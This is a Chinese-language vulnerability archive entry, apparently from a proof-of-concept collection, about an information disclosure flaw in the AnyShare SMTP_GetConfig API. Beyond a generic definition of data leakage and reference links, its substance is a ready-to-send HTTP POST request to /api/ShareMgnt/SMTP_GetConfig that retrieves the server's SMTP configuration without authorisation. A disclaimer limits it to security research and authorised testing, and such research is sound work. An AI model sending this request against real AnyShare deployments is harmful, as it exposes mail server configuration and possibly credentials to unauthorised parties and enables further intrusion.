---
title: 爱数AnyShare SMTP_GetConfig 信息泄露漏洞
cve: ''
severity: 中危
type: 敏感信息泄露
vendor: ''
product: 爱数AnyShare
published: '2025-01-06'
poc: Public
language: http
source: https://stack.chaitin.com/vuldb/detail/e62e4be1-aaa9-4ed6-a351-a43af75c1d8a
biupoc_url: https://poc.biu.life/ti/VOCw-nqrmyhva3z4vdXPCs8eVCywInUkgV8bN7tSbXIIPZouEsAqdeprZ-cy83OSfpB0RlxgBlWfUUTnocrGAwElYbcO5gMwz_18
references:
- https://www.cnblogs.com/0neOr2eR0/p/18712687
- https://cn-sec.com/archives/3596471.html
- https://blog.csdn.net/2303_77176437/article/details/144967117
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://mp.weixin.qq.com/s/KoAku-zy10RkwyMQVUuv6g
---

# 爱数AnyShare SMTP_GetConfig 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/VOCw-nqrmyhva3z4vdXPCs8eVCywInUkgV8bN7tSbXIIPZouEsAqdeprZ-cy83OSfpB0RlxgBlWfUUTnocrGAwElYbcO5gMwz_18) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **漏洞类型**：敏感信息泄露
- **影响产品**：爱数AnyShare
- **收录日期**：2025-01-06
- **PoC 状态**：Public

## 描述

敏感信息泄露漏洞是指由于系统或应用程序的安全措施不足，导致敏感信息（如用户数据、系统配置、内部通信等）被未授权的第三方获取。这种漏洞可能由于不当的配置、缺乏访问控制、不安全的数据处理和传输等原因造成。攻击者可能利用泄露的信息进行进一步的攻击，如身份盗窃、欺诈、数据篡改等。

## PoC

```http
POST /api/ShareMgnt/SMTP_GetConfig HTTP/1.1
Host: 
Accept-Encoding: gzip
Connection: keep-alive
Content-Length: 2
Content-Type: application/json

{}
```

独立文件：[`pocs/2025/2025_爱数anyshare-smtp-getconfig-信息泄露漏洞.http`](../../pocs/2025/2025_爱数anyshare-smtp-getconfig-信息泄露漏洞.http)


## 参考链接

- 来源：https://stack.chaitin.com/vuldb/detail/e62e4be1-aaa9-4ed6-a351-a43af75c1d8a
- https://www.cnblogs.com/0neOr2eR0/p/18712687
- https://cn-sec.com/archives/3596471.html
- https://blog.csdn.net/2303_77176437/article/details/144967117
- https://update.nsfocusglobal.com/update/listNewipsDetail/v/rule5.6.11_v2
- https://zhuanlan.zhihu.com/p/1932214870562047555
- https://mp.weixin.qq.com/s/KoAku-zy10RkwyMQVUuv6g
